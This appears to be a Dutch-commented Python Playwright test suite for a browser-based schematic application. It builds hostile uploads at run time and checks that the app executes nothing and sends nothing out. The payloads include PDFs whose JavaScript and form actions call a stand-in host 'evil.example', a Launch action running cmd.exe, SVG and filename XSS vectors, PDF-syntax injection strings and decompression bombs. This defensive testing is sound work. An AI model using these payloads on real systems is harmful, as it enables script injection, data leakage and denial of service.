"""Aanvallen van buitenaf (1.0.11): wat een kwaadwillige buitenstaander de gebruiker kan toesturen.
Alle aanvalsbestanden worden tijdens de test zelf gemaakt (niets kwaadaardigs in de repo).
 A. PDF's en foto's als achtergrond: JavaScript, Launch/URI/formulieren, XFA, ingebedde bestanden, lettertype-truc, kapotte en
    vermomde bestanden, wachtwoord, en "bommen" (zipbom, reuzenafbeelding, JPEG met valse afmetingen, LZW, PNG/GIF).
    Verwacht: niets uitgevoerd, niets naar buiten, het tabblad blijft leven; een PDF-bom geeft de melding "te zwaar".
 B. Vergiftigde bestandsnamen (foto, PDF, project): enkel als tekst getoond.
 C. Kapotte projectbestanden: geweigerd met een melding, het huidige project blijft ongemoeid.
 E. Kapotte toestand in de browseropslag: het programma start toch, de toestand wordt opzij gezet (niet weggegooid).
 D. De gemaakte PDF: met PDF-code in elk tekstveld en stuurtekens in de klantnaam lukt de PDF, zonder JavaScript of acties.
Gebruik: python3 aanval.py PAGINA.html FIXTURES/   (VS_BROWSER = chromium | firefox | webkit)"""
import sys, os, json, copy, io, zlib, struct, time, tempfile, pathlib
from playwright.sync_api import sync_playwright
from pypdf import PdfReader
from pypdf.generic import IndirectObject
PAGE, FIX = sys.argv[1], sys.argv[2]
URL = pathlib.Path(PAGE).resolve().as_uri(); BR = os.environ.get('VS_BROWSER', 'chromium')
X = 'window.__xss=(window.__xss||0)+1'; EVIL = 'https://evil.example/'
TMP = tempfile.mkdtemp(prefix='aanval-')
OK = [0]; BAD = []
def chk(c, t):
    if c: OK[0] += 1
    else: BAD.append(t)
    print(('ok   ' if c else 'FOUT ') + t, flush=True)

# ---------- aanvalsbestanden maken ----------
def pdf(objs, trailer=''):
    out = b'%PDF-1.7\n%\xe2\xe3\xcf\xd3\n'; offs = []
    for i, o in enumerate(objs, 1):
        offs.append(len(out)); out += f'{i} 0 obj\n'.encode() + (o if isinstance(o, bytes) else o.encode('latin1')) + b'\nendobj\n'
    x = len(out); out += f'xref\n0 {len(objs)+1}\n0000000000 65535 f \n'.encode() + b''.join(f'{o:010d} 00000 n \n'.encode() for o in offs)
    return out + f'trailer\n<< /Size {len(objs)+1} /Root 1 0 R {trailer}>>\nstartxref\n{x}\n%%EOF\n'.encode()
def stream(data, extra=''): return f'<< /Length {len(data)} {extra}>>\nstream\n'.encode('latin1') + data + b'\nendstream'
FONT = '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>'
PAGEO = '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> {x}>>'
CONTENT = b'BT /F1 40 Tf 72 700 Td (Plan) Tj ET ' + b''.join(f'{10+i%500} {10+(i*7)%700} m {20+i%500} {30+(i*7)%700} l S '.encode() for i in range(3000))
def simple(cat='', page='', font=FONT, more=(), trailer=''):
    return pdf([f'<< /Type /Catalog /Pages 2 0 R {cat}>>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>', PAGEO.format(x=page), stream(CONTENT), font] + list(more), trailer)
JS = f"app.alert('x');try{{{X}}}catch(e){{}};this.submitForm('{EVIL}s');app.launchURL('{EVIL}l',true);"
def zstream(chunk, n):
    co = zlib.compressobj(6); parts = [co.compress(chunk) for _ in range(n)]; parts.append(co.flush()); return b''.join(parts)
def img_pdf(w, h, data, filt, cs='/DeviceRGB', bpc=8):
    c = b'q 612 0 0 792 0 0 cm /Im Do Q'
    return pdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
                '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /XObject << /Im 5 0 R >> >> >>', stream(c),
                f'<< /Type /XObject /Subtype /Image /Width {w} /Height {h} /ColorSpace {cs} /BitsPerComponent {bpc} /Filter {filt} /Length {len(data)} >>\nstream\n'.encode() + data + b'\nendstream'])
def png(w, h, rows=None):
    def ch(t, d): return struct.pack('>I', len(d)) + t + d + struct.pack('>I', zlib.crc32(t + d) & 0xffffffff)
    co = zlib.compressobj(9); row = b'\x00' * (1 + (w + 7) // 8); body = b''.join(co.compress(row) for _ in range(h if rows is None else rows)) + co.flush()
    return b'\x89PNG\r\n\x1a\n' + ch(b'IHDR', struct.pack('>IIBBBBB', w, h, 1, 0, 0, 0, 0)) + ch(b'IDAT', body) + ch(b'IEND', b'')
def jpeg_reus():
    # kleinste geldige JPEG (8x8 grijs) met afmetingen 60000 x 60000 in de kop
    j = bytes.fromhex('ffd8ffdb004300' + '01' * 64 + 'ffc0000b080008000801011100ffc4001f0000010501010101010100000000000000000102030405060708090a0bffc400b5100002010303020403050504040000017d01020300041105122131410613516107227114328191a1082342b1c11552d1f02433627282090a161718191a25262728292a3435363738393a434445464748494a535455565758595a636465666768696a737475767778797a838485868788898a92939495969798999aa2a3a4a5a6a7a8a9aab2b3b4b5b6b7b8b9bac2c3c4c5c6c7c8c9cad2d3d4d5d6d7d8d9dae1e2e3e4e5e6e7e8e9eaf1f2f3f4f5f6f7f8f9faffda0008010100003f00fbd3ffd9')
    i = j.find(b'\xff\xc0'); return j[:i + 5] + (60000).to_bytes(2, 'big') + (60000).to_bytes(2, 'big') + j[i + 9:]
def lzw_bom(sets=300):
    bits = []
    for s in range(sets):
        bits += [(256, 9), (48, 9)]; nxt = 258; w = 9
        while nxt < 4094:
            bits.append((nxt, w)); nxt += 1
            if nxt + 1 >= (1 << w) and w < 12: w += 1
    bits.append((257, 12)); out = bytearray(); acc = 0; n = 0
    for c, wd in bits:
        acc = (acc << wd) | c; n += wd
        while n >= 8: n -= 8; out.append((acc >> n) & 255)
    if n: out.append((acc << (8 - n)) & 255)
    return bytes(out)
SVG = f'<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200" onload="{X}"><script>{X}</script><image href="{EVIL}svg.png" width="9" height="9"/><foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="{EVIL}f"/></foreignObject><rect width="200" height="200" fill="red"/></svg>'.encode()
HTML = f'<html><body><script>{X}</script><img src=x onerror="{X}"></body></html>'.encode()
F = {  # naam: (inhoud, verwachting)  'foto' = wordt een achtergrond, 'nee' = geweigerd, 'zwaar' = melding te zwaar, 'leeft' = enkel: niets uitgevoerd
 'plan.pdf': (simple(), 'foto'),
 'javascript.pdf': (simple(f'/OpenAction << /S /JavaScript /JS ({JS}) >> /Names << /JavaScript << /Names [(a) << /S /JavaScript /JS ({JS}) >>] >> >>',
                           f'/AA << /O << /S /JavaScript /JS ({JS}) >> >> /Annots [6 0 R]', more=[f'<< /Type /Annot /Subtype /Link /Rect [0 0 612 792] /A << /S /URI /URI ({EVIL}uri) >> >>']), 'foto'),
 'launch.pdf': (simple('/OpenAction << /S /Launch /F (cmd.exe) /Win << /F (cmd.exe) /P (/c calc) >> >>', '/Annots [6 0 R]',
                       more=[f'<< /Type /Annot /Subtype /Widget /FT /Tx /T (a) /Rect [0 0 600 700] /AA << /F << /S /JavaScript /JS (app.alert(1)) >> >> /A << /S /SubmitForm /F << /FS /URL /F ({EVIL}sub) >> >> >>']), 'foto'),
 'lettertype.pdf': (simple(font=f"<< /Type /Font /Subtype /Type1 /BaseFont /Evil /FontMatrix [1 2 3 4 5 (0\\); {X}; //)] /FontDescriptor << /Type /FontDescriptor /FontName /Evil /Flags 32 /FontBBox [0 0 1 1] /ItalicAngle 0 /Ascent 1 /Descent 0 /CapHeight 1 /StemV 1 >> >>"), 'leeft'),
 'xfa.pdf': (simple('/AcroForm << /Fields [] /XFA 6 0 R /NeedsRendering true >>', more=[stream(f'<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template><subform><field><event activity="initialize"><script contentType="application/x-javascript">{X}</script></event></field></subform></template></xdp:xdp>'.encode())]), 'leeft'),
 'ingebed.pdf': (simple('/Names << /EmbeddedFiles << /Names [(evil.html) 6 0 R] >> >> /OpenAction << /S /GoToE /NewWindow true /T << /R /C /N (evil.html) >> >>', more=['<< /Type /Filespec /F (evil.html) /EF << /F 7 0 R >> >>', stream(HTML, '/Type /EmbeddedFile')]), 'foto'),
 'recursief.pdf': (pdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>', '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /XObject << /X 5 0 R >> >> >>', stream(b'/X Do'), stream(b'/X Do /X Do', '/Type /XObject /Subtype /Form /BBox [0 0 612 792] /Resources << /XObject << /X 5 0 R >> >>')]), 'leeft'),
 'kring.pdf': (pdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [2 0 R] /Count 1 >>']), 'nee'),
 'kapot.pdf': (simple()[:300], 'nee'),
 'html-als.pdf': (HTML, 'nee'),
 'wachtwoord.pdf': (simple().replace(b'trailer\n<<', b'trailer\n<< /Encrypt << /Filter /Standard /V 1 /R 2 /O (aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa) /U (bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb) /P -4 >> /ID [(a)(a)]'), 'nee'),
 'bom-zip.pdf': (pdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>', PAGEO.format(x=''), stream(zstream(b'0 0 m 1 1 l S\n' * 100000, 30), '/Filter /FlateDecode'), FONT]), 'zwaar'),
 'bom-afbeelding.pdf': (img_pdf(30000, 30000, zstream(b'\x00' * (30000 * 3 * 100), 300), '/FlateDecode'), 'leeft'),
 'bom-jpeg.pdf': (img_pdf(60000, 60000, jpeg_reus(), '/DCTDecode'), 'leeft'),
 'bom-lzw.pdf': (pdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>', '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>', stream(lzw_bom(), '/Filter /LZWDecode')]), 'leeft'),
 'bom.png': (png(30000, 30000), 'nee'),
 'valse-maat.png': (png(16, 16).replace(struct.pack('>II', 16, 16), struct.pack('>II', 2**31 - 1, 2**31 - 1)), 'nee'),
 'reus.gif': (b'GIF89a' + struct.pack('<HH', 65535, 65535) + b'\x80\x00\x00' + b'\x00' * 6 + b',\x00\x00\x00\x00' + struct.pack('<HH', 65535, 65535) + b'\x00\x02\x02D\x01\x00;', 'nee'),
 'script.svg': (SVG, 'leeft'),
 'svg-als.png': (SVG, 'leeft'),
 'html-als.png': (HTML, 'nee'),
}
EVILNAME = f'"><img src=x onerror="{X}"><a href="{EVIL}n">EVILNAME</a>'
TYPE = {'pdf': 'application/pdf', 'png': 'image/png', 'svg': 'image/svg+xml', 'gif': 'image/gif', 'vsx': 'application/json'}
INIT = ("window.showSaveFilePicker=undefined;window.showOpenFilePicker=undefined;try{localStorage.setItem('aep_brw','1');localStorage.setItem('aep_upd','0')}catch(e){};"
        "window.__v=[];document.addEventListener('securitypolicyviolation',e=>window.__v.push(e.violatedDirective+'|'+(e.blockedURI||'')));"
        "window.alert=window.confirm=window.prompt=function(){window.__xss=(window.__xss||0)+1000};")
SCAN = """()=>{const E=/evil\\.example/;return {xss:window.__xss||0,v:window.__v.length,
 onattr:[...document.querySelectorAll('*')].filter(e=>[...e.attributes].some(a=>/^on/i.test(a.name)&&/__xss/.test(a.value))).length,
 ext:[...document.querySelectorAll('*')].filter(e=>[...e.attributes].some(a=>/^(href|src|xlink:href|action|style)$/i.test(a.name)&&E.test(a.value.replace(/^data:[\\s\\S]*$/,'')))).length,
 frames:document.querySelectorAll('iframe,embed,object').length}}"""
IMGS = "AEP_plan.get().pages.reduce((a,p)=>a+(p.els||[]).filter(e=>e.type==='img').length,0)"
LIND = json.load(open(os.path.join(FIX, 'lindenlaan.vsx'), encoding='utf-8'))
with sync_playwright() as p:
    br = getattr(p, BR).launch()
    def page():
        c = br.new_context(viewport={'width': 1500, 'height': 1000}, accept_downloads=True); c.add_init_script(INIT)
        pg = c.new_page(); st = {'req': [], 'err': [], 'dood': False}
        pg.on('request', lambda r: st['req'].append(r.url) if not r.url.startswith(('file:', 'data:', 'blob:', 'about:')) else None)
        pg.on('pageerror', lambda e: st['err'].append(str(e)[:100])); pg.on('crash', lambda *_: st.__setitem__('dood', True))
        pg.on('popup', lambda w: st['req'].append('POPUP ' + w.url)); pg.on('dialog', lambda d: (st['err'].append('DIALOOG'), d.dismiss()))
        pg.goto(URL); pg.wait_for_timeout(900)
        if pg.evaluate("!document.getElementById('pj_dlg').hidden"): pg.keyboard.press('Escape')
        return c, pg, st
    def clean(pg, st, t):
        if st['dood']: chk(False, t + ': het tabblad crashte'); return False
        r = pg.evaluate(SCAN)
        chk(not any(r.values()) and not st['req'], f'{t}: niets uitgevoerd, niets naar buiten {r if any(r.values()) else ""}{st["req"][:2] if st["req"] else ""}')
        return True
    def smsg(pg): return pg.evaluate("(document.getElementById('sp_msg')||{}).textContent||''")
    def wait_photo(pg, st, n0):
        t = time.time()
        while time.time() - t < 150 and not st['dood']:
            try:
                m = smsg(pg)
                if pg.evaluate(IMGS) > n0 or (m and 'inladen' not in m.lower()): return m
            except Exception: st['dood'] = True; break
            time.sleep(0.5)
        return 'tijd' if not st['dood'] else 'dood'
    # ---------- A: achtergrond via de knop (alle browsers) en via loslaten (Chromium) ----------
    for name, (data, want) in F.items():
        for how in (['knop', 'loslaten'] if BR == 'chromium' and name in ('javascript.pdf', 'bom-zip.pdf', 'script.svg', 'html-als.png') else ['knop']):
            c, pg, st = page()
            pg.evaluate('v=>{const p=AEP_fmt.read(v).p;AEP_doc.set(p.doc);AEP_sch.set(p.sch);AEP_plan.set(p.plan||null)}', LIND)
            pg.click('#t-sit'); pg.wait_for_timeout(400); n0 = pg.evaluate(IMGS)
            fp = {'name': name, 'mimeType': TYPE[name.rsplit('.', 1)[1]], 'buffer': data}
            if how == 'knop': pg.set_input_files('#sp_file', files=[fp])
            else:
                import base64
                pg.evaluate("""([b,n,t])=>{const s=atob(b),a=new Uint8Array(s.length);for(let i=0;i<s.length;i++)a[i]=s.charCodeAt(i);const dt=new DataTransfer();dt.items.add(new File([a],n,{type:t}));
                  const cv=document.getElementById('sp_cv'),o={dataTransfer:dt,bubbles:true,cancelable:true};cv.dispatchEvent(new DragEvent('dragover',o));cv.dispatchEvent(new DragEvent('drop',o))}""",
                            [base64.b64encode(data).decode(), name, fp['mimeType']])
            m = wait_photo(pg, st, n0); t = f'A {name} ({how})'
            if clean(pg, st, t):
                added = pg.evaluate(IMGS) > n0
                if want == 'foto': chk(added, f'{t}: wordt een achtergrond')
                elif want == 'nee': chk(not added and m not in ('tijd', 'dood'), f'{t}: geweigerd ({m[:50]})')
                elif want == 'zwaar': chk(not added and 'te zwaar' in m, f'{t}: melding te zwaar ({m[:50]})')
                else: chk(m not in ('tijd', 'dood'), f'{t}: afgehandeld ({m[:50]})')
            c.close()
    # ---------- B: vergiftigde bestandsnamen ----------
    for kind in ('foto', 'pdf', 'project'):
        c, pg, st = page()
        if kind == 'project':
            pg.click('#t-proj'); pg.click('#pj_open'); pg.wait_for_timeout(200)
            pg.set_input_files('#pj_upl', files=[{'name': EVILNAME + '.vsx', 'mimeType': 'application/json', 'buffer': json.dumps(LIND).encode()}]); pg.wait_for_timeout(1500)
            if pg.locator('#pj_yes').count() and pg.locator('#pj_yes').is_visible(): pg.click('#pj_yes'); pg.wait_for_timeout(600)
        else:
            pg.click('#t-sit'); pg.wait_for_timeout(300); n0 = pg.evaluate(IMGS)
            d = F['plan.pdf'][0] if kind == 'pdf' else png(64, 64)
            pg.set_input_files('#sp_file', files=[{'name': EVILNAME + ('.pdf' if kind == 'pdf' else '.png'), 'mimeType': 'application/pdf' if kind == 'pdf' else 'image/png', 'buffer': d}])
            wait_photo(pg, st, n0)
        for t in ('proj', 'eend', 'sit', 'exp'): pg.click('#t-' + t); pg.wait_for_timeout(1200 if t == 'exp' else 250)
        clean(pg, st, f'B bestandsnaam ({kind})')
        c.close()
    # ---------- C: kapotte projectbestanden ----------
    CUR = json.load(open(os.path.join(FIX, 'v108-nieuw.json'), encoding='utf-8'))
    BROKEN = {'verdieping null': lambda d: d['plan']['pages'].append(None), 'verdieping tekst': lambda d: d['plan']['pages'].append('x'),
              'muur zonder punten': lambda d: d['plan']['pages'][0]['els'].insert(0, {'type': 'muur', 'a': 'x', 'b': [1, 2]}),
              'tekst zonder plaats': lambda d: d['plan']['pages'][0]['els'].insert(0, {'type': 'tekst', 't': 'a'}),
              'element null': lambda d: d['plan']['pages'][0]['els'].insert(0, None), 'groep null': lambda d: d['sch']['groups'].append(None),
              'kring tekst': lambda d: d['sch']['groups'][0]['kringen'].append('x'), 'verdiepingen object': lambda d: d['plan'].__setitem__('pages', {'a': 1}),
              'verdieping zonder elementen': lambda d: d['plan']['pages'].__setitem__(0, {'name': 'X'}), 'geen verdiepingen': lambda d: d['plan'].__setitem__('pages', []),
              'toestellen voor de rail geen lijst': lambda d: d['sch']['groups'][0].__setitem__('vias', 'x')}
    STATE = "JSON.stringify([AEP_sch.get(),AEP_plan.get().pages.map(p=>Object.assign({},p,{ext:null}))])"
    def opn(pg, nm, d):
        pg.click('#t-proj'); pg.click('#pj_open'); pg.wait_for_timeout(200)
        if pg.locator('#pj_yes').count() and pg.locator('#pj_yes').is_visible(): pg.click('#pj_yes'); pg.wait_for_timeout(300)
        pg.set_input_files('#pj_upl', files=[{'name': nm, 'mimeType': 'application/json', 'buffer': json.dumps(d).encode()}]); pg.wait_for_timeout(1300)
        if pg.locator('#pj_yes').count() and pg.locator('#pj_yes').is_visible(): pg.click('#pj_yes'); pg.wait_for_timeout(500)
    for k, f in BROKEN.items():
        c, pg, st = page(); opn(pg, 'huidig.vsx', CUR); before = pg.evaluate(STATE)
        d = copy.deepcopy(LIND); f(d); opn(pg, 'kapot.vsx', d)
        told = pg.evaluate("/beschadigd|geen VoltSchematix/i.test(document.body.innerText)")
        for _ in range(2): pg.keyboard.press('Escape'); pg.wait_for_timeout(150)
        for t in ('eend', 'sit', 'exp', 'proj'): pg.click('#t-' + t); pg.wait_for_timeout(1000 if t == 'exp' else 250)
        chk(told, f'C {k}: geweigerd met een melding')
        chk(pg.evaluate(STATE) == before, f'C {k}: huidig project ongewijzigd')
        chk(not st['err'], f'C {k}: geen fouten {st["err"][:1]}')
        c.close()
    # ---------- E: vergiftigde browseropslag, daarna herladen (F5) ----------
    for k, ls in {'plan: verdieping zonder elementen': {'aep_plan': {'pages': [{}]}}, 'plan: muur kapot': {'aep_plan': {'pages': [{'name': 'a', 'els': [{'type': 'muur', 'a': 'x'}]}]}},
                  'schema: kringen tekst': {'aep_schema': {'groups': [{'kringen': 'x'}]}}}.items():
        # het vergif wordt gezet net vóór het programma opnieuw start (anders bewaart het programma bij het verlaten zijn eigen toestand eroverheen)
        gif = ''.join(f"localStorage.setItem({json.dumps(k2)},{json.dumps(json.dumps(v2))});" for k2, v2 in ls.items())
        c = br.new_context(viewport={'width': 1500, 'height': 1000})
        c.add_init_script(INIT + "if(sessionStorage.getItem('aep_s')&&!sessionStorage.getItem('gif')){sessionStorage.setItem('gif','1');" + gif + "}")
        pg = c.new_page(); st = {'req': [], 'err': [], 'dood': False}; pg.on('pageerror', lambda e: st['err'].append(str(e)[:100]))
        pg.goto(URL); pg.wait_for_timeout(900); pg.reload(); pg.wait_for_timeout(1300)
        if pg.evaluate("!document.getElementById('pj_dlg').hidden"): pg.keyboard.press('Escape')
        for t in ('eend', 'sit', 'exp', 'proj'): pg.click('#t-' + t); pg.wait_for_timeout(1000 if t == 'exp' else 250)
        chk(pg.evaluate("!!(window.AEP_plan&&window.AEP_sch)") and not st['err'], f'E {k}: het programma start gewoon {st["err"][:1]}')
        key = list(ls)[0]
        chk(pg.evaluate(f"localStorage.getItem('{key}_beschadigd')!==null"), f'E {k}: kapotte toestand opzij gezet, niet weggegooid')
        c.close()
    # ---------- D: de gemaakte PDF ----------
    PAY = "EVILPDF) Tj ET /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /A << /S /URI /URI (" + EVIL + "u) >> endstream endobj BT (\\"
    def inj(o):
        if isinstance(o, dict): return {k: inj(v) for k, v in o.items()}
        if isinstance(o, list): return [inj(v) for v in o]
        return o + ' ' + PAY if isinstance(o, str) and not o.startswith('data:') else o
    d = inj(copy.deepcopy(LIND)); d['doc']['k_naam'] = 'Familie\u0000 ‮fdp.exe Voorbeeld'
    c, pg, st = page()
    pg.evaluate('v=>{const p=AEP_fmt.read(v).p;AEP_doc.set(p.doc);AEP_sch.set(p.sch);AEP_plan.set(p.plan||null);AEP_print.set(p.print||null)}', d)
    pg.click('#t-exp'); pg.wait_for_timeout(2500); pg.click('#pr_pdf'); pg.wait_for_selector('#pdf_ok', timeout=15000)
    try:
        with pg.expect_download(timeout=240000) as dl: pg.click('#pdf_ok')
        nm = dl.value.suggested_filename; data = open(dl.value.path(), 'rb').read(); r = PdfReader(io.BytesIO(data)); found = set(); seen = set()
        def walk(o, depth=0):
            if depth > 60: return
            if isinstance(o, IndirectObject):
                if o.idnum in seen: return
                seen.add(o.idnum); o = o.get_object()
            if isinstance(o, dict):
                for k2, v in o.items():
                    if k2 in ('/JavaScript', '/JS', '/AA', '/Launch', '/URI', '/SubmitForm', '/EmbeddedFile', '/GoToR', '/GoToE', '/XFA', '/AcroForm', '/Annots', '/Names'): found.add(k2)
                    walk(v, depth + 1)
            elif isinstance(o, list):
                for v in o: walk(v, depth + 1)
        walk(r.trailer)
        oa = r.trailer['/Root'].get('/OpenAction')
        chk(len(r.pages) > 0, f'D PDF gemaakt ({len(r.pages)} pagina\'s)')
        chk(not found, f'D geen JavaScript, acties of formulieren in de PDF {sorted(found)}')
        chk(oa is None or (isinstance(oa, list) and str(oa[1]) == '/FitH'), f'D OpenAction is enkel de beginweergave ({oa})')
        chk(not any(ord(ch) < 32 or 0x202a <= ord(ch) <= 0x202e for ch in nm), f'D bestandsnaam zonder stuurtekens ({nm!r})')
    except Exception as e:
        chk(False, f'D PDF maken: {str(e)[:120]} | {pg.evaluate("document.getElementById(\'pr_msg\').textContent")}')
    clean(pg, st, 'D PDF maken')
    c.close()
    br.close()
print(f'{BR}: {OK[0]} ok, {len(BAD)} fout')
for b in BAD: print('  -', b)
sys.exit(1 if BAD else 0)
